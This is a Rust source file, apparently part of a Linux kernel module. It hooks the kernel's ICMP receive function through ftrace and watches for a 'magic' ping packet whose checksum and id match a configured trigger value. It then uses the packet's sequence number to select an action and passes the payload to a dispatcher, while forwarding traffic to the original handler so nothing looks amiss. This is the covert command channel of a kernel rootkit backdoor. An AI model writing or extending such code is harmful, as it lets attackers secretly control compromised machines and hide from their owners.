#![allow(dead_code)]

use core::ffi::{c_int, c_void};
use core::ptr;
use core::sync::atomic::{AtomicUsize, Ordering};

use kernel::c_str;
use kernel::prelude::*;

use crate::action::{self, ActionKind};
use crate::config;
use crate::hook::FtraceHook;
use crate::raw::{icmphdr, sk_buff};

static mut HOOK: FtraceHook = FtraceHook::new(c_str!("icmp_rcv"));
static ORIGINAL: AtomicUsize = AtomicUsize::new(0);
static CALLS: AtomicUsize = AtomicUsize::new(0);

pub fn install() -> Result<()> {
    // SAFETY: HOOK is a static FtraceHook and only accessed here/remove; addr_of_mut avoids aliasing.
    unsafe {
        let hook = &mut *ptr::addr_of_mut!(HOOK);
        hook.install(hook_icmp_rcv as *const c_void)?;
        ORIGINAL.store(hook.address as usize, Ordering::Relaxed);
    }
    Ok(())
}

pub fn remove() {
    // SAFETY: HOOK is a static FtraceHook; remove() is idempotent and safe to call after install.
    unsafe {
        (*ptr::addr_of_mut!(HOOK)).remove();
    }
    ORIGINAL.store(0, Ordering::Relaxed);
}

// SAFETY: ftrace invokes this replacement with the original function arguments (valid skb).
#[inline(never)]
unsafe extern "C" fn hook_icmp_rcv(skb: *mut sk_buff) -> c_int {
    // SAFETY: skb is non-null; the linear-data check guarantees the ICMP header and data
    // are within skb->data..skb->data+len before any pointer dereference.
    unsafe {
        if !skb.is_null() && (*skb).data_len == 0 {
            let ptr = (*skb).data;
            let total = (*skb).len as usize;
            if !ptr.is_null() && total >= 10 {
                let icmph = ptr as *const icmphdr;
                let icmp_csum = u16::from_be((*icmph).checksum as u16);
                let icmp_id = u16::from_be((*icmph).un.echo.id as u16);
                let magic = ((icmp_csum as u32) << 16) | icmp_id as u32;

                if (*icmph).type_ == 8
                    && (*icmph).code == 0
                    && magic == config::TRIGGER_ICMP_MAGIC
                {
                    let seq = u16::from_be((*icmph).un.echo.sequence as u16);
                    if let Some(kind) = ActionKind::from_seq(seq) {
                        // SAFETY: total >= 10 and data_len == 0, so ptr+8..ptr+total is the
                        // linear ICMP data without the trailing 2-byte checksum pad.
                        let data = core::slice::from_raw_parts(ptr.add(8), total - 10);
                        if action::dispatch(kind, data).is_err() {
                            pr_err!("action {:?} failed\n", kind);
                        }
                    }
                }
            }
        }
        // SAFETY: ORIGINAL was stored from the resolved icmp_rcv address in install().
        let orig: unsafe extern "C" fn(*mut sk_buff) -> c_int =
            core::mem::transmute(ORIGINAL.load(Ordering::Relaxed));
        let ret = orig(skb);
        CALLS.fetch_add(1, Ordering::Relaxed);
        ret
    }
}
